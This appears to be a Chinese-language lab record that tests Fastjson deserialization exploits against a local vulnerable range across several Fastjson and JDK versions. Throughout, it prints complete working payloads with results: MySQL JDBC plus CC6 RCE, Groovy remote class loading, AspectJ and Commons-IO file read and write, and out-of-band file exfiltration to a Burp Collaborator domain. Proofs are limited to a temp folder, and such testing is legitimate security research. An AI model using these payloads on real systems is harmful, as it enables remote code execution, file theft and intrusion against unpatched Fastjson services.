# Fastjson 真实可利用兼容性矩阵记录

- 记录时间：2026-07-11
- 靶场地址：`http://127.0.0.1:7070`
- 当前批次：`Fastjson 1.2.83 + JDK 1.8.0_191`
- Burp 代理：`127.0.0.1:8080`
- 安全边界：所有命令执行证明只写入 `<LEGACY_PROJECT_ROOT>\poc-temp\write`
- 本机可用 JDK：`jdk1.8.0_191`、`jdk-11.0.2`、`jdk-17.0.12`、`jdk-26.0.1`

## 一、当前批次结论

| Fastjson | JDK | 依赖 | POC | 页面状态 | 真实利用结果 | 证明 |
|:--|:--|:--|:--|:--|:--|:--|
| `1.2.83` | `1.8.0_191` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.83` | `1.8.0_191` | `groovy:3.0.9` + 本地 HTTP 托管类 | `v180-groovy` | 可用 | 成功 | `poc-temp\write\v180-groovy-proof.txt` |
| `1.2.83` | `11.0.2` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.83` | `11.0.2` | `groovy:3.0.9` + 本地 HTTP 托管类 | `v180-groovy` | 可用 | 成功 | `poc-temp\write\v180-groovy-proof.txt` |
| `1.2.83` | `17.0.12` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.83` | `17.0.12` | `groovy:3.0.9` + 本地 HTTP 托管类 | `v180-groovy` | 可用 | 成功 | `poc-temp\write\v180-groovy-proof.txt` |
| `1.2.83` | `26.0.1` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.83` | `26.0.1` | `groovy:3.0.9` + 本地 HTTP 托管类 | `v180-groovy` | 可用 | 成功 | `poc-temp\write\v180-groovy-proof.txt` |
| `1.2.80` | `1.8.0_191` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.80` | `1.8.0_191` | `groovy:3.0.9` + 本地 HTTP 托管类 | `v180-groovy` | 可用 | 成功 | `poc-temp\write\v180-groovy-proof.txt` |
| `1.2.80` | `1.8.0_191` | `aspectjtools:1.9.5` | `v180-aspectj` | 可用 | 成功 | 响应回显 `poc-temp\read\v180-aspectj-read-proof.txt` |
| `1.2.68` | `1.8.0_191` | `commons-io:2.6` | `v168-readfile` | 可用 | 成功 | 响应出现 `CharSequenceReader#charSequence` |
| `1.2.68` | `1.8.0_191` | `commons-io:2.6` | `v168-write-jdk8` | 可用 | 成功 | 8KB+ 输入写入 `poc-temp\write\v168-write-long-doc-proof.txt` |
| `1.2.68` | `1.8.0_191` | `commons-io:2.6` | `v168-lockable-dir` | 可用 | 成功 | `poc-temp\write\lockable-created-dir` 被创建 |
| `1.2.68` | `1.8.0_191` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.68` | `1.8.0_191` | `aspectjtools:1.9.5` | `v180-aspectj` | 可用 | 成功 | 响应回显 `poc-temp\read\v180-aspectj-read-proof.txt` |
| `1.2.68` | `11.0.2` | `commons-io:2.6` | `v168-readfile` | 可用 | 成功 | 响应出现 `CharSequenceReader#charSequence` |
| `1.2.68` | `11.0.2` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `1.2.68` | `17.0.12` | `commons-io:2.6` | `v168-readfile` | JDK17 下应灰色 | 失败 | Nashorn URLReader 不适配，未出现命中特征 |
| `1.2.68` | `17.0.12` | `mysql-connector-java:5.1.47` + fake MySQL + CC6 | `v168-mysql` | 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |

结论：`v168-mysql` 和 `v180-groovy` 在当前自建靶场的 `1.2.83 + JDK8/JDK11/JDK17/JDK26` 环境下都是真实可利用，不是仅触发连接或解析报错。页面中 Groovy 标题已从 `1.2.76~1.2.80` 修正为 `1.2.76~1.2.83`。

## 二、环境确认

请求：

```http
GET /api/info HTTP/1.1
Host: 127.0.0.1:7070
Connection: close
```

实际结果摘要：

```json
{
  "fastjsonVersion": "1.2.83",
  "autoTypeEnabled": true,
  "jdkVersion": "1.8.0_191",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": true
  }
}
```

## 三、POC-1：1.2.83 MySQL JDBC 反序列化 RCE

### 前置条件

- Fastjson：`1.2.83`
- JDK：`1.8.0_191`
- MySQL Connector/J：`5.1.47`
- fake MySQL：`poc-temp\tools\MySQL_Fake_Server\server.py`
- ysoserial：`<TOOL_DIR>\ysoserial-all.jar`
- fake MySQL 用户：`mysql_cc6_write`
- fake MySQL 配置命令只写入：`poc-temp\write\v168-mysql-yso-proof.txt`

本轮 fake MySQL 配置中的 proof 命令：

```text
cmd.exe /c echo FASTJSON_V168_MYSQL_ON_1283_JDK8_PROOF_20260711><LEGACY_PROJECT_ROOT>\poc-temp\write\v168-mysql-yso-proof.txt
```

启动 fake MySQL：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.lang.AutoCloseable",
  "@type": "com.mysql.jdbc.JDBC4Connection",
  "hostToConnectTo": "127.0.0.1",
  "portToConnectTo": 3306,
  "info": {
    "user": "mysql_cc6_write",
    "password": "pass",
    "maxAllowedPacket": "655360",
    "statementInterceptors": "com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor",
    "autoDeserialize": "true",
    "allowLoadLocalInfile": "true",
    "NUM_HOSTS": "1"
  },
  "databaseToConnectTo": "dbname",
  "url": ""
}
```

预期结果：

- fake MySQL 收到 `mysql_cc6_write` 登录。
- JDBC `ServerStatusDiffInterceptor` 触发服务端返回的 CC6 序列化对象。
- `poc-temp\write\v168-mysql-yso-proof.txt` 被写入。
- HTTP 可能返回 `success=true`，也可能在 JDBC 后续流程中报错；最终以 proof 文件为准。

实际结果：

```json
{
  "endpoint": "/api/parse",
  "fastjsonVersion": "1.2.83",
  "autoTypeEnabled": true,
  "success": true,
  "parsedType": "com.mysql.jdbc.JDBC4Connection"
}
```

证明文件：

```text
poc-temp\write\v168-mysql-yso-proof.txt
FASTJSON_V168_MYSQL_ON_1283_JDK8_PROOF_20260711
```

判定：成功。

## 四、JDK11 / JDK17 / JDK26 追加验证

这部分使用同一套页面 payload，不额外添加 JVM 强制开放参数。

### 4.1 JDK11 结果

环境确认：

```json
{
  "fastjsonVersion": "1.2.83",
  "jdkVersion": "11.0.2",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": false
  }
}
```

`v168-mysql` 实际结果：

```json
{
  "success": true,
  "parsedType": "com.mysql.jdbc.JDBC4Connection"
}
```

证明文件：

```text
FASTJSON_V168_MYSQL_ON_1283_JDK11_PROOF_20260711
```

`v180-groovy` 实际结果：

```text
step1: JSONException: set property error, org.codehaus.groovy.control.CompilationFailedException#unit
step2: JSONException: create instance error, null, public org.codehaus.groovy.tools.javac.JavaStubCompilationUnit(...)
proof: FASTJSON_V180_GROOVY_PROOF_20260710
```

判定：两项均成功。JDK11 下内置 BCEL ClassLoader 不存在，因此 JDK8 内置 BCEL 类链不能直接按 JDK8 结论复用。

### 4.2 JDK17 结果

环境确认：

```json
{
  "fastjsonVersion": "1.2.83",
  "jdkVersion": "17.0.12",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": false
  }
}
```

`v168-mysql` 证明文件：

```text
FASTJSON_V168_MYSQL_ON_1283_JDK17_PROOF_20260711
```

`v180-groovy` 证明文件：

```text
FASTJSON_V180_GROOVY_PROOF_20260710
```

判定：两项均成功。JDK17 下同样不能把依赖 JDK8 内置 BCEL 的 POC 标为天然可用。

### 4.3 JDK26 结果

环境确认：

```json
{
  "fastjsonVersion": "1.2.83",
  "jdkVersion": "26.0.1",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": false
  }
}
```

启动提示：

- Maven 和 Tomcat 在 JDK26 下出现 restricted/native access/final field mutation 等警告。
- 服务仍正常启动，`/api/info` 可访问。

`v168-mysql` 证明文件：

```text
FASTJSON_V168_MYSQL_ON_1283_JDK26_PROOF_20260711
```

`v180-groovy` 证明文件：

```text
FASTJSON_V180_GROOVY_PROOF_20260710
```

判定：两项均成功。JDK26 可以作为当前靶场运行环境，但存在未来 JDK 版本兼容性警告，报告中需要单独标注。

## 五、POC-2：1.2.83 Groovy ASTTransformation RCE

### 前置条件

- Fastjson：`1.2.83`
- JDK：`1.8.0_191`
- Groovy：`3.0.9`
- HTTP 托管目录：`poc-temp\tools\groovy-http`
- 服务文件：`META-INF\services\org.codehaus.groovy.transform.ASTTransformation`
- 恶意类：`GroovyPoc.class`
- 执行动作只写入：`poc-temp\write\v180-groovy-proof.txt`

启动本地 HTTP 托管：

```powershell
Set-Location .\poc-temp\tools\groovy-http
python -m http.server 9999 --bind 127.0.0.1
```

托管验证：

```http
GET /META-INF/services/org.codehaus.groovy.transform.ASTTransformation HTTP/1.1
Host: 127.0.0.1:9999
Connection: close
```

预期返回：

```text
GroovyPoc
```

### 第一步：缓存异常类

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.lang.Exception",
  "@type": "org.codehaus.groovy.control.CompilationFailedException",
  "unit": {}
}
```

预期结果：

- 响应通常返回 `set property error, org.codehaus.groovy.control.CompilationFailedException#unit`。
- 这一步不是最终执行点，重点是完成缓存。

实际结果：

```text
失败: JSONException: set property error, org.codehaus.groovy.control.CompilationFailedException#unit
```

### 第二步：触发远程类加载

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "org.codehaus.groovy.control.ProcessingUnit",
  "@type": "org.codehaus.groovy.tools.javac.JavaStubCompilationUnit",
  "config": {
    "@type": "org.codehaus.groovy.control.CompilerConfiguration",
    "classpathList": "http://127.0.0.1:9999/"
  }
}
```

预期结果：

- HTTP 端通常返回 `JavaStubCompilationUnit(...)` 构造阶段异常。
- 本地 HTTP 服务被访问。
- `GroovyPoc` 被加载后写入 `poc-temp\write\v180-groovy-proof.txt`。

实际结果：

```text
失败: JSONException: create instance error, null, public org.codehaus.groovy.tools.javac.JavaStubCompilationUnit(...)
```

证明文件：

```text
poc-temp\write\v180-groovy-proof.txt
FASTJSON_V180_GROOVY_PROOF_20260710
```

说明：测试前已删除旧 proof 文件，step2 后重新生成，证明这是本轮请求触发的真实执行。文件内容中的日期来自已编译的 `GroovyPoc.class` 内置字符串，不影响可用性判定。

判定：成功。

## 六、页面修正

已修正页面内容：

- `src\main\resources\templates\login.html`
- Groovy 标题：`Groovy RCE (1.2.76~1.2.83)`
- Groovy 版本标签：`1.2.76~1.2.83`

本次没有修改 `vRange` 逻辑，因为页面兼容规则此前已经是：

```javascript
'v180-groovy':{min:'1.2.76',max:'1.2.83'}
```

## 七、Fastjson 1.2.80 + JDK8 批次

说明：启动参数指定 `-Dfastjson.version=1.2.80`。`/api/info` 中显示 `fastjsonVersion=1.2.76`，这是 Fastjson `1.2.76+` 版本探测显示特征；Maven 属性确认值为 `1.2.80`。

环境确认：

```json
{
  "fastjsonVersion": "1.2.76",
  "jdkVersion": "1.8.0_191",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": true
  }
}
```

### 7.1 v168-mysql

请求包同“POC-1：1.2.83 MySQL JDBC 反序列化 RCE”，仅运行环境切换为 `1.2.80 + JDK8`。

实际 HTTP 结果：

```json
{
  "fastjsonVersion": "1.2.76",
  "success": true,
  "parsedType": "com.mysql.jdbc.JDBC4Connection"
}
```

证明文件：

```text
FASTJSON_V168_MYSQL_ON_1280_JDK8_PROOF_20260711
```

判定：成功。

### 7.2 v180-groovy

请求包同“POC-2：1.2.83 Groovy ASTTransformation RCE”。

实际结果：

```text
step1: JSONException: set property error, org.codehaus.groovy.control.CompilationFailedException#unit
step2: JSONException: create instance error, null, public org.codehaus.groovy.tools.javac.JavaStubCompilationUnit(...)
proof: FASTJSON_V180_GROOVY_PROOF_20260710
```

判定：成功。测试前已删除旧 proof，step2 后重新生成。

### 7.3 v180-aspectj

前置条件：

- Fastjson：`1.2.80`
- JDK：`1.8.0_191`
- 依赖：`aspectjtools:1.9.5`
- 读取目标：`poc-temp\read\v180-aspectj-read-proof.txt`
- 目标内容：`FASTJSON_V180_ASPECTJ_READ_PROOF_20260710`

第一步请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.lang.Exception",
  "@type": "org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"
}
```

第一步实际结果：

```json
{
  "success": true,
  "parsedType": "org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"
}
```

第二步请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.lang.Character"{
    "c": {
      "@type": "org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit",
      "@type": "org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit",
      "fileName": "<LEGACY_PROJECT_ROOT>/poc-temp/read/v180-aspectj-read-proof.txt"
    }
  }
}
```

预期结果：

- 响应抛出 `can not cast to char`。
- 错误信息中出现 `contents` 字段，回显读取到的临时 proof 文件内容。

实际结果：

```text
JSONException: can not cast to char, value : {"c":{"contents":"FASTJSON_V180_ASPECTJ_READ_PROOF_20260710\n", ...}}
```

判定：成功。

## 八、Fastjson 1.2.68 + JDK8 批次

环境确认：

```json
{
  "fastjsonVersion": "1.2.68",
  "jdkVersion": "1.8.0_191",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": true
  }
}
```

### 8.1 v168-readfile：Commons-IO 报错盲读

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-readfile-local-byte.json 的完整内容粘贴到这里>
```

预期结果：

- 当前 payload 读取 `poc-temp\read\v168-read-proof.txt` 的第一个字节。
- 如果猜中字节，响应中出现 `org.apache.commons.io.input.CharSequenceReader#charSequence`。

实际结果：

```text
失败: JSONException: set property error, org.apache.commons.io.input.CharSequenceReader#charSequence
```

判定：成功。这里的 `失败` 是接口包装的 Fastjson 异常，不代表 POC 失败；关键证据是出现正确字节命中特征。

### 8.2 v168-write-jdk8：Commons-IO 8KB 写文件复测成功

测试目标：

- 目标文件：`poc-temp\write\v168-write-long-doc-proof.txt`
- 安全边界：只在项目 `poc-temp` 内读写。

本轮测试写法：

| 写法 | 结果 | 说明 |
|:--|:--|:--|
| 页面原 payload：`WriterOutputStream.charsetName` + URLReader | 失败 | 只创建 0 字节文件 |
| 修正 `$ref` 为 `$.x.input` / `$.x.branch` | 失败 | `XmlStreamReader(...)` 构造失败，仍只产生 0 字节文件 |
| 按资料改输出侧为 `charset` | 失败 | 当前环境 `WriterOutputStream(java.io.Writer, java.lang.String, int, boolean)` 构造失败 |
| 直接 `CharSequenceReader` 写字符串 | 失败 | 请求阻塞，未生成 proof，不适合页面使用 |
| XML 源文件复制：`URLReader(file://...v168-write-source-xml.txt)` + `XmlStreamReader` | 失败 | HTTP 返回 `success=true`，但 `poc-temp\write\v168-write-xml-source-copy-proof.txt` 长度为 0，不能算真实写入 |
| FastJsonParty 原结构复刻：`x` 包装 + `CharSequenceReader` 特殊字符串 + `WriterOutputStream.charset` | 失败 | `/api/parse` 返回 `ReaderInputStream(java.io.Reader,java.lang.String,int)` 实例化失败，目标文件未创建 |
| 同一 payload 改发 `/api/templates` | 失败 | 即使开启 `Feature.SupportNonPublicField`，仍在 `ReaderInputStream` 输入侧失败，目标文件未创建 |
| JDK11 写文件链对照：`MarshalOutputStream + InflaterOutputStream + FileOutputStream` | 失败 | 当前 JDK8 返回 `default constructor not found. class sun.rmi.server.MarshalOutputStream`，目标文件未创建 |
| FastJsonParty 原结构 + `CharSequenceReader` 内容大于 8192 字节 + `WriterOutputStream.charsetName` | 成功 | 落地文件长度 8192 字节，开头 proof 正确 |

关键修正：

- 知识库明确说明 Commons-IO `2.0~2.6` 写文件时，传入内容必须大于 8192 字节，并且实际只写入前 8KB。
- 之前短 proof 文本不满足这个条件，因此只创建 0 字节文件或构造失败。
- 当前页面 payload 已替换为 `src\main\resources\static\payloads\v168-commons-io-copy-write.json`，内容为 8KB+ 的安全 proof 字符串，只写入项目临时目录。

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-commons-io-copy-write.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 返回 `success=true`。
- `poc-temp\write\v168-write-long-doc-proof.txt` 存在。
- 文件长度为 `8192` 字节。
- 文件开头为 `FASTJSON_V168_JDK8_COMMONS_IO_LONG_WRITE_PROOF_20260711`。

实际结果：

```text
poc-temp\write\v168-write-long-doc-proof.txt
Length: 8192
FASTJSON_V168_JDK8_COMMONS_IO_LONG_WRITE_PROOF_20260711AAAA...
```

判定：成功。

注意事项：

- Windows 下该链可能让 Java 进程短时间持有目标文件句柄；如果删除 proof 文件时报“文件被占用”，重启靶场进程即可释放。
- 该链只证明任意文本写入能力。页面仍不提供真实 JSP Webshell，`v168-write-jsp` 保持灰色安全预览。
- `MarshalOutputStream + InflaterOutputStream` 是 JDK11 方向，不适合作为当前 JDK8 替代链。

### 8.2.1 v168-readfile-dns：Commons-IO DNSLog 外带读文件成功

测试目标：

- 源文件：`poc-temp\read\v168-read-proof.txt`
- 当前文件开头：`FAST...`
- 正确字节：`F = 70`
- 错误字节对照：`X = 88`

本地可观察验证：

- 启动本地 HTTP 监听器：`127.0.0.1:18080`
- 正确字节 payload 使用 URL：`http://127.0.0.1:18080/v168-dnslog-match-F`
- 错误字节 payload 使用 URL：`http://127.0.0.1:18080/v168-dnslog-wrong-X`

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-readfile-dnslog.json 的完整内容粘贴到这里，并替换 YOUR-DNSLOG-DOMAIN>
```

正确字节实际结果：

```json
{
  "endpoint": "/api/parse",
  "fastjsonVersion": "1.2.68",
  "autoTypeEnabled": true,
  "success": true,
  "parsedType": "com.alibaba.fastjson.JSONObject"
}
```

本地监听器证据：

```text
GET /v168-dnslog-match-F HTTP/1.1
```

错误字节实际结果：

```json
{
  "endpoint": "/api/parse",
  "fastjsonVersion": "1.2.68",
  "autoTypeEnabled": true,
  "success": false,
  "message": "失败: NullPointerException: null"
}
```

错误字节监听器结果：

```text
未出现 /v168-dnslog-wrong-X
```

OAST/Burp Collaborator 版本：

- 已发送正确字节 payload 到：
  `http://v168-f-20260711-1806.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com`
- 预期结果：Burp Collaborator 中出现该子域名的 DNS/HTTP 记录。

判定：成功。该链可以用于无回显条件下按字节外带读取文件内容。

### 8.2.2 v180-aspectj：AspectJ 报错回显读文件成功

说明：

- 知识库把 AspectJ 读文件主要归在 `Fastjson >=1.2.73 && <=1.2.80`。
- 当前靶场实测显示，在 `Fastjson 1.2.68 + JDK8 + aspectjtools:1.9.5 + /api/parse 开启 autoTypeSupport` 条件下，读文件 payload 仍然可用。
- 依赖类 `org.aspectj.ajde.Ajde`、`org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit`、`org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException` 均可被当前 JVM 加载。

第一步请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v180-aspectj-step1.json 的完整内容粘贴到这里>
```

第一步结果：

```json
{
  "success": true,
  "parsedType": "org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"
}
```

补充对照：

- `poc-temp\v180-aspectj-step2.json` 在 `1.2.68` 下返回 `autoType is not support. java.lang.Class`。
- 这个拦截不影响当前读文件 payload 的实际回显结果。

读文件请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v180-aspectj-readfile.json 的完整内容粘贴到这里>
```

实际响应关键片段：

```text
can not cast to char, value : {"c":{"contents":"FASTJSON_V180_ASPECTJ_READ_PROOF_20260710\n","fileName":"<LEGACY_PROJECT_ROOT>/poc-temp/read/v180-aspectj-read-proof.txt","mainTypeName":"v180-aspectj-read-proof"}}
```

判定：成功。页面已将 `v180-aspectj` 可用范围扩展为 `1.2.68~1.2.80`。

页面规则更新：

```javascript
'v168-readfile':{min:'1.2.67',max:'1.2.68'},
'v168-readfile-dns':{min:'1.2.67',max:'1.2.68'},
'v168-write-jdk11':{max:'0.0.0'},
'v168-write-jdk8':{min:'1.2.37',max:'1.2.68'},
'v168-lockable-dir':{min:'1.2.37',max:'1.2.68'},
'v168-write-jsp':{max:'0.0.0'},
'v168-mysql':{min:'1.2.47',max:'1.2.83'},
'v180-aspectj':{min:'1.2.68',max:'1.2.80'}
```

### 8.2.3 v168-lockable-dir：LockableFileWriter 创建目录成功

知识库里的 `jre/classes` 利用需要先创建目标目录。真实攻击场景会把 `lockDir` 指向 JDK 目录，但本轮安全复现只验证 Commons-IO 链的目录创建副作用，目标限制在项目临时目录：

- 已有文件：`poc-temp\write\v168-lockable-existing.txt`
- 待创建目录：`poc-temp\write\lockable-created-dir`
- 靶场环境：`Fastjson 1.2.68 + JDK 1.8.0_191 + commons-io 2.6`

Burp 原始请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

{
  "@type": "java.lang.AutoCloseable",
  "@type": "org.apache.commons.io.output.WriterOutputStream",
  "writer": {
    "@type": "org.apache.commons.io.output.LockableFileWriter",
    "file": "<LEGACY_PROJECT_ROOT>/poc-temp/write/v168-lockable-existing.txt",
    "encoding": "UTF-8",
    "append": true,
    "lockDir": "<LEGACY_PROJECT_ROOT>/poc-temp/write/lockable-created-dir"
  },
  "charset": "UTF-8",
  "bufferSize": 8193,
  "writeImmediately": true
}
```

预期结果：

- HTTP 端可能返回 `create instance error`，因为目录创建发生在对象构造阶段，后续 `WriterOutputStream` 实例化仍可能报错。
- 只要 `poc-temp\write\lockable-created-dir` 被创建，即证明该副作用链可用。

实测结果：

```json
{
  "endpoint": "/api/parse",
  "fastjsonVersion": "1.2.68",
  "autoTypeEnabled": true,
  "success": false,
  "message": "失败: JSONException: create instance error, null, public org.apache.commons.io.output.LockableFileWriter(java.io.File,java.nio.charset.Charset,boolean,java.lang.String) throws java.io.IOException"
}
```

文件系统证据：

```text
Test-Path poc-temp\write\lockable-created-dir
True
```

依赖探测结果（通过 Burp 代理发包到 `/api/tools/check-class`）：

| 类名 | 结果 | 说明 |
|:---|:---|:---|
| `org.apache.commons.io.output.LockableFileWriter` | 存在 | 目录创建链前置类满足 |
| `org.apache.commons.io.output.WriterOutputStream` | 存在 | 目录创建链包装类满足 |
| `sun.rmi.server.MarshalOutputStream` | 存在 | 类存在，但 JDK8 下缺默认构造，不能因此点亮 JDK11 写文件链 |
| `java.net.http.HttpClient` | 不存在 | 当前不是 JDK11，JDK11 原生写文件链保持灰色 |

判定：成功。该 POC 可作为 `jre/classes` 类加载打法的前置目录创建验证，但页面禁止把目标改成真实 JDK 目录；真实类加载、内存马、Webshell 落地步骤仍保持灰色说明，不作为当前安全靶场默认可执行项。

### 8.3 v168-mysql：MySQL JDBC 反序列化 RCE

Burp 原始请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

前置工具：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

实际 HTTP 结果：

```json
{
  "fastjsonVersion": "1.2.68",
  "success": true,
  "parsedType": "com.mysql.jdbc.JDBC4Connection"
}
```

证明文件：

```text
FASTJSON_V168_MYSQL_ON_1268_JDK8_PROOF_20260711
```

判定：成功。

### 8.4 JDK11 / JDK17 追加结果

JDK11 环境：

```json
{
  "fastjsonVersion": "1.2.68",
  "jdkVersion": "11.0.2",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": false
  }
}
```

JDK11 结果：

| POC | 结果 | 证据 |
|:--|:--|:--|
| `v168-readfile` | 成功 | 响应出现 `CharSequenceReader#charSequence` |
| `v168-mysql` | 成功 | `FASTJSON_V168_MYSQL_ON_1268_JDK11_PROOF_20260711` |

JDK17 环境：

```json
{
  "fastjsonVersion": "1.2.68",
  "jdkVersion": "17.0.12",
  "availableGadgets": {
    "JdbcRowSetImpl": true,
    "TomcatDBCP": true,
    "BCEL ClassLoader": false
  }
}
```

JDK17 结果：

| POC | 结果 | 说明 |
|:--|:--|:--|
| `v168-readfile` | 失败 | 响应为语法/类型链路失败，未出现 `CharSequenceReader#charSequence`；该 payload 依赖 `jdk.nashorn.api.scripting.URLReader`，JDK17 不满足当前页面 payload 条件 |
| `v168-mysql` | 成功 | `FASTJSON_V168_MYSQL_ON_1268_JDK17_PROOF_20260711` |

页面更新：

- 新增 JDK 条件：`v168-readfile` 只在 JDK8/JDK11 下点亮，JDK17+ 自动变灰。
- `test_page_compat.py` 已同步 JDK 条件，避免脚本只按 Fastjson 版本误判。

## 九、下一轮待测

下一轮建议按下面顺序继续补齐矩阵：

| 优先级 | 版本/JDK | POC | 目的 |
|:--|:--|:--|:--|
| 1 | `1.2.80 + JDK8/11/17/26` | `v180-groovy`、`v180-aspectj` | 复核高版本利用页面标签 |
| 2 | `1.2.68 + JDK8/11/17/26` | `v168-readfile`、`v168-write-jdk8`、`v168-mysql` | 复核文件读写和 MySQL 范围 |
| 3 | `1.2.67/1.2.61/1.2.60 + JDK8` | Shiro / Commons-Configuration JNDI | 复核边界版本是否只在对应版本点亮 |
| 4 | `1.2.47/1.2.24 + JDK8` | JNDI、BCEL、MyBatis、C3P0 | 复核低版本核心链 |
